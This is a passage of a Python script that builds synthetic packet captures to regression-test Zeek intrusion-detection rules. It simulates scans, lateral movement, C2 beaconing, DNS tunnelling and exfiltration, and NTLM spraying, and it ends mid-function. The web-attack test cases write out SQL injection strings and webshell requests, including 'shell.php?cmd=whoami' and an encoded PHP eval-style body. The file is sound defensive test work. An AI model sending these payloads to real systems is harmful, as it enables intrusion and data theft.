#!/usr/bin/env python3
"""nsm_rules 회귀 테스트용 합성 pcap 생성기.

각 pcap 은 한 룰(또는 상관 시나리오)을 대상으로 하며, 같은 파일 안에
  - 탐지되어야 하는 호스트(positive)
  - 비슷하지만 탐지되면 안 되는 호스트(negative)
를 함께 넣는다. 호스트 IP 별 기대 결과는 tests/btest/rules/*.zeek 에 적혀 있다.

  내부망: 10.0.0.0/8 (Zeek 기본 사설 대역 = local)
  외부망: 93.184.215.0/24 (공인 대역. 192.0.2/24 등 문서용 대역은 Zeek 가 사설로 취급하므로 쓰지 않는다)

SumStats epoch 판정 룰(06/13/15/16)은 epoch 가 끝나야 결과가 나오므로,
마지막에 무관한 "tick" 패킷을 넣어 네트워크 시각을 epoch 이후로 진행시킨다.

사용법:
  pip install scapy cryptography
  python3 tests/gen_pcaps.py tests/pcaps
"""

import argparse
import datetime as dt
import os
import random
import string
import struct
import uuid as uuidlib

from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap

T0 = dt.datetime(2026, 11, 9, 0, 0, 0, tzinfo=dt.timezone.utc).timestamp()
RNG = random.Random(20261109)

DNS_SERVER = "10.0.0.53"
TICK_SRC, TICK_DST = "10.255.0.1", "10.255.0.2"


def mac_of(ip):
    """IP 로부터 결정적인 로컬 MAC 을 만든다."""
    parts = [int(x) for x in ip.split(".")]
    return "02:00:%02x:%02x:%02x:%02x" % tuple(parts)


class Capture:
    def __init__(self):
        self.pkts = []

    def add(self, pkt, t):
        pkt.time = t
        self.pkts.append(pkt)

    def l3(self, src, dst):
        return Ether(src=mac_of(src), dst=mac_of(dst)) / IP(src=src, dst=dst)

    def tick(self, t):
        """네트워크 시각을 진행시키기 위한 무관한 UDP 패킷."""
        self.add(self.l3(TICK_SRC, TICK_DST) / UDP(sport=40000, dport=9) / Raw(b"tick"), t)

    def write(self, path):
        self.pkts.sort(key=lambda p: float(p.time))
        wrpcap(path, self.pkts)


class Tcp:
    """시퀀스 번호를 추적하는 TCP 세션 헬퍼."""

    MSS = 1400

    def __init__(self, cap, cli, srv, dport, sport=None):
        self.cap, self.cli, self.srv, self.dport = cap, cli, srv, dport
        self.sport = sport or RNG.randint(40000, 60000)
        self.cseq = RNG.randint(1, 2**31)
        self.sseq = RNG.randint(1, 2**31)

    def _c(self, flags, t, data=b""):
        p = self.cap.l3(self.cli, self.srv) / TCP(sport=self.sport, dport=self.dport, flags=flags,
                                                   seq=self.cseq, ack=self.sseq if "A" in flags else 0)
        if data:
            p = p / Raw(data)
        self.cap.add(p, t)

    def _s(self, flags, t, data=b""):
        p = self.cap.l3(self.srv, self.cli) / TCP(sport=self.dport, dport=self.sport, flags=flags,
                                                   seq=self.sseq, ack=self.cseq)
        if data:
            p = p / Raw(data)
        self.cap.add(p, t)

    def handshake(self, t):
        self._c("S", t)
        self.cseq += 1
        self._s("SA", t + 0.001)
        self.sseq += 1
        self._c("A", t + 0.002)
        return t + 0.003

    def rejected(self, t):
        """SYN -> RST/ACK (닫힌 포트)."""
        self._c("S", t)
        self.cseq += 1
        self._s("RA", t + 0.001)
        return t + 0.002

    def client_send(self, data, t, skip=0):
        """클라이언트 데이터 전송. skip 바이트만큼 시퀀스를 건너뛴다(대용량 전송 모사)."""
        self.cseq += skip
        for i in range(0, len(data), self.MSS):
            chunk = data[i:i + self.MSS]
            self._c("PA", t, chunk)
            self.cseq += len(chunk)
            t += 0.0005
        self._s("A", t)
        return t + 0.001

    def server_send(self, data, t, ack_each=False):
        for i in range(0, len(data), self.MSS):
            chunk = data[i:i + self.MSS]
            self._s("PA", t, chunk)
            self.sseq += len(chunk)
            t += 0.0005
            if ack_each:                       # 다운로드: 내부 클라이언트가 세그먼트마다 ACK
                self._c("A", t)
                t += 0.0005
        self._c("A", t)
        return t + 0.001

    def close(self, t):
        self._c("FA", t)
        self.cseq += 1
        self._s("FA", t + 0.001)
        self.sseq += 1
        self._c("A", t + 0.002)
        return t + 0.003


def rand_bytes(n):
    return bytes(RNG.getrandbits(8) for _ in range(n))


# --------------------------------------------------------------------------- 01/02 스캔

def port_scan(cap, scanner, target, ports, t):
    for p in ports:
        Tcp(cap, scanner, target, p).rejected(t)
        t += 0.05
    return t


def host_scan(cap, scanner, targets, port, t):
    for dst in targets:
        Tcp(cap, scanner, dst, port).rejected(t)
        t += 0.05
    return t


def gen_port_scan(out):
    cap = Capture()
    port_scan(cap, "10.0.0.5", "10.0.0.9", range(1000, 1030), T0)      # 30 포트: 탐지
    port_scan(cap, "10.0.0.6", "10.0.0.9", range(2000, 2010), T0 + 5)  # 10 포트: 미탐
    cap.tick(T0 + 90)
    cap.write(os.path.join(out, "port_scan.pcap"))


def gen_host_scan(out):
    cap = Capture()
    hosts = ["10.0.1.%d" % i for i in range(1, 31)]
    host_scan(cap, "10.0.0.5", hosts, 445, T0)       # 445 30대: 탐지
    host_scan(cap, "10.0.0.6", hosts, 443, T0 + 5)   # 443 은 기본 제외 포트: 미탐
    cap.tick(T0 + 90)
    cap.write(os.path.join(out, "host_scan.pcap"))


# --------------------------------------------------------------------------- 06 SMB

def smb2_tree_connect(path, msg_id):
    path_b = path.encode("utf-16-le")
    hdr = (b"\xfeSMB" + struct.pack("<HHI", 64, 0, 0) + struct.pack("<HH", 3, 1)
           + struct.pack("<II", 0, 0) + struct.pack("<Q", msg_id) + struct.pack("<II", 0, 0)
           + struct.pack("<Q", 0x1000 + msg_id) + b"\x00" * 16)
    body = struct.pack("<HHHH", 9, 0, 64 + 8, len(path_b)) + path_b
    msg = hdr + body
    return b"\x00" + struct.pack(">I", len(msg))[1:] + msg   # NetBIOS session header


def smb_tree_connect(cap, src, dst, share, t):
    s = Tcp(cap, src, dst, 445)
    t = s.handshake(t)
    t = s.client_send(smb2_tree_connect("\\\\%s\\%s" % (dst, share), 2), t)
    return s.close(t + 0.01)


def gen_smb(out):
    cap = Capture()
    t = T0
    # 10.0.0.20: 관리 공유를 3대에 접근 -> 탐지 (설정 임계 2대)
    for dst, share in (("10.0.0.21", "ADMIN$"), ("10.0.0.22", "ADMIN$"), ("10.0.0.23", "C$")):
        t = smb_tree_connect(cap, "10.0.0.20", dst, share, t + 1)
    # 10.0.0.30: IPC$ 와 일반 공유만 3대 -> 미탐
    for dst, share in (("10.0.0.21", "IPC$"), ("10.0.0.22", "IPC$"), ("10.0.0.23", "share")):
        t = smb_tree_connect(cap, "10.0.0.30", dst, share, t + 1)
    # 10.0.0.31: 관리 공유지만 1대뿐 -> 미탐
    t = smb_tree_connect(cap, "10.0.0.31", "10.0.0.21", "ADMIN$", t + 1)
    # 10.0.0.32: 프린터 드라이버 공유 print$ 를 3대에 접근(정상 숨김 공유) -> 미탐
    for dst in ("10.0.0.21", "10.0.0.22", "10.0.0.23"):
        t = smb_tree_connect(cap, "10.0.0.32", dst, "print$", t + 1)
    cap.tick(T0 + 200)
    cap.write(os.path.join(out, "smb_admin_share.pcap"))


# --------------------------------------------------------------------------- 15 RDP

def rdp_connect_request(user):
    cookie = ("Cookie: mstshash=%s\r\n" % user).encode()
    neg = b"\x01\x00\x08\x00\x03\x00\x00\x00"
    var = cookie + neg
    x224 = bytes([6 + len(var), 0xE0, 0, 0, 0, 0, 0]) + var
    return b"\x03\x00" + struct.pack(">H", 4 + len(x224)) + x224


def rdp_connect(cap, src, dst, user, t):
    s = Tcp(cap, src, dst, 3389)
    t = s.handshake(t)
    t = s.client_send(rdp_connect_request(user), t)
    return s.close(t + 0.01)


def gen_rdp(out):
    cap = Capture()
    t = T0
    for i in range(41, 45):                       # 10.0.0.40 -> 4대: 탐지 (임계 3대)
        t = rdp_connect(cap, "10.0.0.40", "10.0.0.%d" % i, "administrator", t + 1)
    for i in range(41, 43):                       # 10.0.0.45 -> 2대: 미탐
        t = rdp_connect(cap, "10.0.0.45", "10.0.0.%d" % i, "helpdesk", t + 1)
    cap.tick(T0 + 200)
    cap.write(os.path.join(out, "rdp_lateral.pcap"))


# --------------------------------------------------------------------------- 16 SSH

def ssh_session(cap, src, dst, t, dport=22):
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.server_send(b"SSH-2.0-OpenSSH_9.6\r\n", t + 0.01)
    t = s.client_send(b"SSH-2.0-OpenSSH_9.6\r\n" + rand_bytes(1500), t + 0.01)
    t = s.server_send(rand_bytes(1200), t + 0.02)
    t = s.client_send(rand_bytes(600), t + 0.05)
    return s.close(t + 0.1)


def ssh_syn_only(cap, src, dst, t):
    return Tcp(cap, src, dst, 22).rejected(t)


def gen_ssh(out):
    cap = Capture()
    t = T0
    for i in range(51, 55):                       # 10.0.0.50 -> 4대 세션 성립: 탐지 (임계 3대)
        t = ssh_session(cap, "10.0.0.50", "10.0.0.%d" % i, t + 1)
    for i in range(51, 55):                       # 10.0.0.55 -> 4대 SYN 만(거부): 미탐
        t = ssh_syn_only(cap, "10.0.0.55", "10.0.0.%d" % i, t + 1)
    cap.tick(T0 + 200)
    cap.write(os.path.join(out, "ssh_lateral.pcap"))


# --------------------------------------------------------------------------- 07 HTTP 비커닝

def http_get(cap, src, dst, host, t, dport=80):
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    req = ("GET /c2/%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
           % (RNG.randint(1, 9999), host)).encode()
    t = s.client_send(req, t)
    t = s.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok", t + 0.05)
    return s.close(t + 0.01)


def beacon(cap, src, dst, host, start, intervals):
    t = start
    http_get(cap, src, dst, host, t)
    for iv in intervals:
        t += iv
        http_get(cap, src, dst, host, t)
    return t


def gen_beacon(out):
    cap = Capture()
    # 10.0.0.60: 30초 주기 14회 -> 탐지 (연속 12회)
    beacon(cap, "10.0.0.60", "93.184.215.14", "update.beacon-c2.net", T0, [30] * 13)
    # 10.0.0.61: 불규칙 간격 14회 -> 미탐
    irregular = [5, 47, 13, 90, 22, 61, 8, 120, 35, 17, 75, 40, 9]
    beacon(cap, "10.0.0.61", "93.184.215.15", "news.example.org", T0 + 3, irregular)
    # 10.0.0.62: 30초 주기인데 중간 비콘 2개가 빠짐(60초 간격) -> 누락 허용으로 탐지
    missed = [30, 30, 60, 30, 30, 30, 60, 30, 30, 30, 30, 30, 30]
    beacon(cap, "10.0.0.62", "93.184.215.17", "sync.beacon-c2.net", T0 + 7, missed)
    cap.tick(T0 + 1200)
    cap.write(os.path.join(out, "http_beacon.pcap"))


# --------------------------------------------------------------------------- 09/12 TLS

def tls_record(ct, payload, ver=0x0303):
    return bytes([ct]) + struct.pack(">HH", ver, len(payload)) + payload


def tls_hs(htype, body):
    return bytes([htype]) + struct.pack(">I", len(body))[1:] + body


def tls_ext(etype, data):
    return struct.pack(">HH", etype, len(data)) + data


def client_hello(sni=None, ciphers=(0xC02F, 0xC030, 0x009C), groups=(0x001D, 0x0017)):
    exts = b""
    if sni:
        name = sni.encode()
        entry = b"\x00" + struct.pack(">H", len(name)) + name
        exts += tls_ext(0x0000, struct.pack(">H", len(entry)) + entry)
    exts += tls_ext(0x000A, struct.pack(">H", 2 * len(groups)) + b"".join(struct.pack(">H", g) for g in groups))
    exts += tls_ext(0x000B, b"\x01\x00")
    exts += tls_ext(0x000D, b"\x00\x04\x04\x01\x05\x01")
    body = (b"\x03\x03" + rand_bytes(32) + b"\x00"
            + struct.pack(">H", 2 * len(ciphers)) + b"".join(struct.pack(">H", c) for c in ciphers)
            + b"\x01\x00" + struct.pack(">H", len(exts)) + exts)
    return tls_record(22, tls_hs(1, body), ver=0x0301)


def server_hello(cert_der=None, cipher=0xC02F):
    body = b"\x03\x03" + rand_bytes(32) + b"\x00" + struct.pack(">H", cipher) + b"\x00"
    msgs = tls_hs(2, body)
    if cert_der:
        one = struct.pack(">I", len(cert_der))[1:] + cert_der
        msgs += tls_hs(11, struct.pack(">I", len(one))[1:] + one)
    msgs += tls_hs(14, b"")
    return tls_record(22, msgs)


def self_signed_cert_der(cn, sans=()):
    """결정적인 자체서명 인증서 (Ed25519 고정 키 + 고정 유효기간, 선택적 SAN)."""
    from cryptography import x509
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.x509.oid import NameOID

    key = Ed25519PrivateKey.from_private_bytes(bytes(range(1, 33)))
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, cn)])
    builder = (x509.CertificateBuilder()
               .subject_name(name).issuer_name(name)
               .public_key(key.public_key())
               .serial_number(20261109)
               .not_valid_before(dt.datetime(2026, 1, 1, tzinfo=dt.timezone.utc))
               .not_valid_after(dt.datetime(2027, 1, 1, tzinfo=dt.timezone.utc)))
    if sans:
        builder = builder.add_extension(
            x509.SubjectAlternativeName([x509.DNSName(d) for d in sans]), critical=False)
    cert = builder.sign(key, None)
    return cert.public_bytes(serialization.Encoding.DER)


def tls_session(cap, src, dst, t, sni=None, cert_der=None, ciphers=(0xC02F, 0xC030, 0x009C),
                upload_skip=0, dport=443):
    """TLS 1.2 핸드셰이크 완료(ssl_established)까지 + 선택적 대용량 업로드."""
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.client_send(client_hello(sni, ciphers), t)
    t = s.server_send(server_hello(cert_der), t + 0.02)
    t = s.client_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.client_send(tls_record(23, rand_bytes(200)), t + 0.01)
    if upload_skip:
        t = s.client_send(tls_record(23, rand_bytes(200)), t + 1, skip=upload_skip)
    t = s.server_send(tls_record(23, rand_bytes(100)), t + 0.01)
    return s.close(t + 0.01)


def gen_tls_c2(out):
    cap = Capture()
    t = T0
    # 10.0.0.70: SNI 없음 + 자체서명 인증서 -> 점수 3 (탐지)
    #   같은 목적지로 2초 뒤 한 번 더 -> 억제창(suppress_enc_c2) 안이므로 notice 는 1건이어야 함
    cert = self_signed_cert_der("c2.invalid")
    t = tls_session(cap, "10.0.0.70", "93.184.215.20", t + 1, sni=None, cert_der=cert)
    t = tls_session(cap, "10.0.0.70", "93.184.215.20", t + 2, sni=None, cert_der=cert)
    # 10.0.0.71: SNI 있음, 인증서 없음 -> 점수 0 (미탐)
    t = tls_session(cap, "10.0.0.71", "93.184.215.21", t + 1, sni="www.example.com")
    # 10.0.0.72: SNI 없음, 고유한 ClientHello -> 점수 1 (기본 미탐, JA3 차단목록 추가 시 탐지)
    t = tls_session(cap, "10.0.0.72", "93.184.215.22", t + 1, sni=None,
                    ciphers=(0x0035, 0x002F, 0x000A))
    # SNI-인증서 일치 판정(sni_matches_cert) 케이스. 셋 다 자체서명(+2)이라 불일치(+1)면 점수 3 으로 탐지.
    # 10.0.0.73: 와일드카드 인증서 *.example.com 이 SNI www.example.com 과 일치 -> 미탐
    t = tls_session(cap, "10.0.0.73", "93.184.215.23", t + 1, sni="www.example.com",
                    cert_der=self_signed_cert_der("*.example.com"))
    # 10.0.0.74: 인증서 CN attacker.invalid 가 SNI login.bank.example 과 불일치 -> 탐지
    t = tls_session(cap, "10.0.0.74", "93.184.215.24", t + 1, sni="login.bank.example",
                    cert_der=self_signed_cert_der("attacker.invalid"))
    # 10.0.0.75: CN 은 example.org 지만 SAN 에 www.example.com 이 있어 일치 -> 미탐
    t = tls_session(cap, "10.0.0.75", "93.184.215.25", t + 1, sni="www.example.com",
                    cert_der=self_signed_cert_der("example.org", sans=("example.org", "www.example.com")))
    cap.tick(t + 180)   # notice_aggregation dedup_window(1분) 만료까지 진행
    cap.write(os.path.join(out, "tls_c2.pcap"))


# --------------------------------------------------------------------------- 10/12 대용량 유출

def bulk_upload(cap, src, dst, dport, skip, t):
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.client_send(rand_bytes(500), t)
    t = s.client_send(rand_bytes(500), t + 1, skip=skip)
    return s.close(t + 0.01)


def gen_exfil(out):
    mb = 1024 * 1024
    cap = Capture()
    t = T0
    t = bulk_upload(cap, "10.0.0.80", "93.184.215.30", 8443, 60 * mb, t + 1)   # 외부 60MB: 10 탐지
    t = bulk_upload(cap, "10.0.0.81", "93.184.215.31", 8443, 10 * mb, t + 1)   # 외부 10MB: 미탐
    t = bulk_upload(cap, "10.0.0.82", "10.0.0.83", 8443, 60 * mb, t + 1)       # 내부 60MB: 미탐
    # 10.0.0.84: 클라우드(SNI uploads.dropboxapi.com) 60MB -> 12 탐지 (+10 도 함께)
    t = tls_session(cap, "10.0.0.84", "93.184.215.32", t + 1, sni="uploads.dropboxapi.com",
                    upload_skip=60 * mb)
    # 10.0.0.85: 일반 사이트(SNI www.example.com) 60MB -> 12 미탐 (10 은 탐지)
    t = tls_session(cap, "10.0.0.85", "93.184.215.33", t + 1, sni="www.example.com",
                    upload_skip=60 * mb)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "exfil.pcap"))


# --------------------------------------------------------------------------- 14 볼륨 집계

def gen_volume(out):
    cap = Capture()
    t = T0
    s = Tcp(cap, "10.0.0.90", "93.184.215.40", 9000)      # 80KB 실제 전송: 탐지(테스트 임계 50KB)
    t = s.handshake(t)
    t = s.client_send(rand_bytes(80 * 1024), t)
    t = s.close(t)
    s = Tcp(cap, "10.0.0.91", "93.184.215.41", 9000)      # 20KB: 미탐
    t = s.handshake(t + 1)
    t = s.client_send(rand_bytes(20 * 1024), t)
    t = s.close(t)
    # 10.0.0.92: 500KB 다운로드(내부는 ACK 만 보냄) -> 미탐 (ACK 헤더를 전송량으로 세지 않아야 함)
    s = Tcp(cap, "10.0.0.92", "93.184.215.42", 9000)
    t = s.handshake(t + 1)
    t = s.client_send(b"GET /big HTTP/1.1\r\n\r\n", t)
    t = s.server_send(rand_bytes(500 * 1024), t, ack_each=True)
    t = s.close(t)
    # 10.0.0.93: 장기 연결. T0+10초에 80KB 업로드 후 150초 동안 열려 있다가 종료 -> 종료 전(첫 1분 안) 탐지
    s = Tcp(cap, "10.0.0.93", "93.184.215.43", 9001)
    lt = s.handshake(T0 + 10)
    lt = s.client_send(rand_bytes(80 * 1024), lt)
    lt = s.client_send(b"keepalive", T0 + 150)
    s.close(T0 + 160)
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "volume_aggregate.pcap"))


# --------------------------------------------------------------------------- 13 DGA

def dns_exchange(cap, client, qname, rcode, t, answer=None):
    qid = RNG.randint(1, 65535)
    sport = RNG.randint(20000, 60000)
    q = cap.l3(client, DNS_SERVER) / UDP(sport=sport, dport=53) / DNS(id=qid, rd=1, qd=DNSQR(qname=qname))
    cap.add(q, t)
    an = DNSRR(rrname=qname, type="A", ttl=60, rdata=answer) if answer else None
    r = cap.l3(DNS_SERVER, client) / UDP(sport=53, dport=sport) / DNS(
        id=qid, qr=1, rd=1, ra=1, rcode=rcode, qd=DNSQR(qname=qname), an=an)
    cap.add(r, t + 0.002)


def rand_label(n):
    return "".join(RNG.choice(string.ascii_lowercase) for _ in range(n))


def gen_dga(out):
    cap = Capture()
    t = T0
    for i in range(60):   # 10.0.0.100: 30자 무작위 라벨 NXDOMAIN 60건 -> 탐지
        dns_exchange(cap, "10.0.0.100", rand_label(30) + ".com", 3, t + i * 2)
    for i in range(60):   # 10.0.0.101: 10자 무작위 라벨 NXDOMAIN 60건 -> 탐지 (이전 지표로는 미탐, 검토 H4)
        dns_exchange(cap, "10.0.0.101", rand_label(10) + ".com", 3, t + 1 + i * 2)
    words = ["mail", "file", "print", "portal", "server", "old", "backup", "test", "dev", "web",
             "shop", "news", "cloud", "data", "intra", "office", "home", "smart", "global", "korea"]
    for i in range(60):   # 10.0.0.103: 단어 조합형 미등록 도메인 NXDOMAIN 60건(설정 오류 등) -> 미탐
        dns_exchange(cap, "10.0.0.103", RNG.choice(words) + RNG.choice(words) + ".com", 3, t + 1.2 + i * 2)
    for i in range(60):   # 10.0.0.104: 9자 무작위 라벨 + co.kr 접미사 NXDOMAIN 60건 -> 탐지
        dns_exchange(cap, "10.0.0.104", "www." + rand_label(9) + ".co.kr", 3, t + 1.4 + i * 2)
    for i in range(60):   # 10.0.0.105: 12자 16진수 라벨 NXDOMAIN 60건 -> 탐지
        hexlabel = "".join(RNG.choice("0123456789abcdef") for _ in range(12))
        dns_exchange(cap, "10.0.0.105", hexlabel + ".net", 3, t + 1.6 + i * 2)
    names = ["www.example.com", "mail.example.org", "intranet.corp.local", "update.example.net"]
    for i in range(60):   # 10.0.0.102: 정상 조회(NXDOMAIN 5건) -> 미탐
        if i % 12 == 0:
            dns_exchange(cap, "10.0.0.102", "typo-%d.example.com" % i, 3, t + 0.5 + i * 2)
        else:
            dns_exchange(cap, "10.0.0.102", names[i % len(names)], 0, t + 0.5 + i * 2,
                         answer="93.184.215.%d" % (100 + i % 50))
    cap.tick(T0 + 25 * 60)      # dga_interval(10분) epoch 를 두 번 넘긴다
    cap.write(os.path.join(out, "dga.pcap"))


# --------------------------------------------------------------------------- 상관: 정찰 -> C2

def gen_chain(out):
    cap = Capture()
    port_scan(cap, "10.0.0.5", "10.0.0.9", range(1000, 1030), T0)
    beacon(cap, "10.0.0.5", "93.184.215.14", "update.beacon-c2.net", T0 + 60, [30] * 13)
    # 비교군: 10.0.0.7 은 스캔 없이 비커닝만 -> 단일 탐지만, 상관 없음
    beacon(cap, "10.0.0.7", "93.184.215.16", "cdn.beacon-c2.net", T0 + 61, [30] * 13)
    cap.tick(T0 + 900)
    cap.write(os.path.join(out, "chain_recon_c2.pcap"))


# --------------------------------------------------------------------------- 08 DNS 터널링·유출

def dns_query_only(cap, client, qname, qtype, t):
    q = cap.l3(client, DNS_SERVER) / UDP(sport=RNG.randint(20000, 60000), dport=53) / DNS(
        id=RNG.randint(1, 65535), rd=1, qd=DNSQR(qname=qname, qtype=qtype))
    cap.add(q, t)


def rand_from(alphabet, n):
    return "".join(RNG.choice(alphabet) for _ in range(n))


def gen_dns_tunnel(out):
    cap = Capture()
    t = T0
    hexchars = "0123456789abcdef"
    b32 = "abcdefghijklmnopqrstuvwxyz234567"
    for i in range(80):   # 10.0.0.110: 40자 hex 라벨 TXT 질의 80건 -> 터널링 탐지
        dns_query_only(cap, "10.0.0.110", "%s.t.evil-tunnel.com" % rand_from(hexchars, 40), "TXT", t + i * 1.5)
    for i in range(680):  # 10.0.0.111: 50자 base32 라벨 680건(약 34KB) -> 유출 탐지(테스트 임계 32KB)
        dns_query_only(cap, "10.0.0.111", "%s.x.exfil-dns.net" % rand_from(b32, 50), "A", t + 0.3 + i * 0.15)
    for i in range(80):   # 10.0.0.112: CDN형 짧은 무작위 서브도메인 80건 -> 미탐
        dns_query_only(cap, "10.0.0.112", "r%d---sn-%s.cdn-video.example.com" % (i % 9, rand_from(hexchars + "xyz", 8)),
                       "A", t + 0.6 + i * 1.5)
    words = ["shop", "news", "bank", "mall", "game", "food", "book", "tour", "car", "home"]
    for i in range(80):   # 10.0.0.113: 국내 사이트 80곳(www.<단어><n>.co.kr) -> 미탐 (co.kr 은 사이트별로 집계)
        dns_query_only(cap, "10.0.0.113", "www.%s%d.co.kr" % (words[i % 10], i), "A", t + 0.9 + i * 1.5)
    for i in range(80):   # 10.0.0.114: AV 평판 조회(sophosxl.net) 80건 -> 미탐 (기본 예외)
        dns_query_only(cap, "10.0.0.114", "%s.sxl.sophosxl.net" % rand_from(hexchars, 40), "A", t + 1.2 + i * 1.5)
    cap.tick(T0 + 11 * 60)      # dnstun_interval(5분) epoch 를 두 번 넘긴다
    cap.write(os.path.join(out, "dns_tunnel.pcap"))


# --------------------------------------------------------------------------- 03/04 웹 공격

WEB_SERVER = "10.0.10.80"


def http_req(cap, src, dst, method, uri, t, body=b"", host="intranet.corp.example"):
    s = Tcp(cap, src, dst, 80)
    t = s.handshake(t)
    head = "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n" % (method, uri, host)
    if body:
        head += "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n" % len(body)
    t = s.client_send(head.encode() + b"\r\n" + body, t)
    t = s.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/html\r\n\r\nok", t + 0.02)
    return s.close(t + 0.01)


def gen_web_attack(out):
    cap = Capture()
    t = T0
    reqs = [
        # SQLi
        ("10.0.0.120", WEB_SERVER, "GET", "/item.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", b""),
        ("10.0.0.121", WEB_SERVER, "GET", "/search?q=select%20from%20the%20list%20%23top", b""),
        ("10.0.0.122", WEB_SERVER, "POST", "/login", b"user=admin%27+or+1%3D1--&pw=x"),
        ("10.0.0.123", WEB_SERVER, "GET", "/p?id=1%2527%2520or%25201%253D1", b""),
        ("10.0.0.124", "93.184.215.50", "GET", "/item.php?id=1%27%20UNION%20SELECT%20a,b%20FROM%20t--", b""),
        # 웹쉘
        ("10.0.0.125", WEB_SERVER, "GET", "/uploads/shell.php?cmd=whoami", b""),
        ("10.0.0.126", WEB_SERVER, "GET", "/app/view?c=blue&cmd=refresh", b""),
        ("10.0.0.127", WEB_SERVER, "POST", "/images/x.php",
         b"z0=%40ini_set%28%22display_errors%22%2C%220%22%29%3B%40set_time_limit%280%29%3Becho%28%22ok%22%29%3B"),
        ("10.0.0.128", WEB_SERVER, "GET", "/index.php?page=about", b""),
        ("10.0.0.129", WEB_SERVER, "GET", "/static/js/shell.js", b""),
    ]
    for src, dst, method, uri, body in reqs:
        t = http_req(cap, src, dst, method, uri, t + 1, body)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "web_attack.pcap"))


# --------------------------------------------------------------------------- 05 NTLM 스프레이

NTLM_SERVER = "10.0.0.5"
SPNEGO_OID = bytes.fromhex("2b0601050502")
NTLMSSP_OID = bytes.fromhex("2b06010401823702020a")
STATUS_MORE_PROCESSING = 0xC0000016
STATUS_LOGON_FAILURE = 0xC000006D


def der(tag, body):
    n = len(body)
    if n < 0x80:
        ln = bytes([n])
    elif n < 0x100:
        ln = bytes([0x81, n])
    else:
        ln = bytes([0x82]) + struct.pack(">H", n)
    return bytes([tag]) + ln + body


def ntlm_negotiate():
    return b"NTLMSSP\x00" + struct.pack("<II", 1, 0x00000207) + b"\x00" * 16


def ntlm_challenge(target="CORP"):
    name = target.encode("utf-16-le")
    flags = 0x00000207 | 0x00010000                       # unicode·oem·request_target·ntlm + target_type_domain
    head = b"NTLMSSP\x00" + struct.pack("<I", 2) + struct.pack("<HHI", len(name), len(name), 48)
    head += struct.pack("<I", flags) + rand_bytes(8) + b"\x00" * 8 + struct.pack("<HHI", 0, 0, 48 + len(name))
    return head + name


def ntlm_authenticate(domain, user, workstation="WS01"):
    d, u, w = (x.encode("utf-16-le") for x in (domain, user, workstation))
    lm, nt = b"\x00" * 24, rand_bytes(24)
    off = 64
    fields, payload = b"", b""
    for blob in (lm, nt, d, u, w, b""):
        fields += struct.pack("<HHI", len(blob), len(blob), off + len(payload))
        payload += blob
    return b"NTLMSSP\x00" + struct.pack("<I", 3) + fields + struct.pack("<I", 0x00000201) + payload


def spnego_init(mech_token):
    mech_types = der(0xa0, der(0x30, der(0x06, NTLMSSP_OID)))
    body = der(0x30, mech_types + der(0xa2, der(0x04, mech_token)))
    return der(0x60, der(0x06, SPNEGO_OID) + der(0xa0, body))


def spnego_resp(neg_state=None, mech_token=None, with_mech=False):
    args = b""
    if neg_state is not None:
        args += der(0xa0, der(0x0a, bytes([neg_state])))
    if with_mech:
        args += der(0xa1, der(0x06, NTLMSSP_OID))
    if mech_token is not None:
        args += der(0xa2, der(0x04, mech_token))
    return der(0xa1, der(0x30, args))


def smb2_hdr(command, msg_id, status=0, response=False, session_id=0):
    return (b"\xfeSMB" + struct.pack("<HHIHHII", 64, 1, status, command, 1, 1 if response else 0, 0)
            + struct.pack("<QII", msg_id, 0xFEFF, 0) + struct.pack("<Q", session_id) + b"\x00" * 16)


def nbss(msg):
    return b"\x00" + struct.pack(">I", len(msg))[1:] + msg


def smb2_session_setup_req(msg_id, blob, session_id=0):
    body = struct.pack("<HBBIIHHQ", 25, 0, 1, 1, 0, 64 + 24, len(blob), 0) + blob
    return nbss(smb2_hdr(1, msg_id, session_id=session_id) + body)


def smb2_session_setup_resp(msg_id, status, blob, session_id):
    if status in (0, STATUS_MORE_PROCESSING):
        body = struct.pack("<HHHH", 9, 0, 64 + 8, len(blob)) + blob
    else:                                                   # SMB2 ERROR 응답(보안 버퍼 없음)
        body = struct.pack("<HBBI", 9, 0, 0, 0) + b"\x00"
    return nbss(smb2_hdr(1, msg_id, status=status, response=True, session_id=session_id) + body)


def ntlm_smb_login(cap, src, dst, domain, user, ok, t):
    """SMB2 세션 설정 2왕복(NEGOTIATE/CHALLENGE, AUTHENTICATE/결과)."""
    s = Tcp(cap, src, dst, 445)
    t = s.handshake(t)
    sid = RNG.randint(1, 2**40)
    t = s.client_send(smb2_session_setup_req(1, spnego_init(ntlm_negotiate())), t)
    t = s.server_send(smb2_session_setup_resp(1, STATUS_MORE_PROCESSING,
                                              spnego_resp(1, ntlm_challenge(), with_mech=True), sid), t + 0.002)
    t = s.client_send(smb2_session_setup_req(2, spnego_resp(mech_token=ntlm_authenticate(domain, user)), sid),
                      t + 0.002)
    if ok:
        t = s.server_send(smb2_session_setup_resp(2, 0, spnego_resp(0), sid), t + 0.01)
    else:
        t = s.server_send(smb2_session_setup_resp(2, STATUS_LOGON_FAILURE, b"", sid), t + 0.01)
    return s.close(t + 0.01)


def gen_ntlm_spray(out):
    cap = Capture()
    t = T0
    users = ["user%02d" % i for i in range(1, 13)]
    # .140: 12개 계정 실패(스프레이) -> 탐지 (임계 10)
    for u in users:
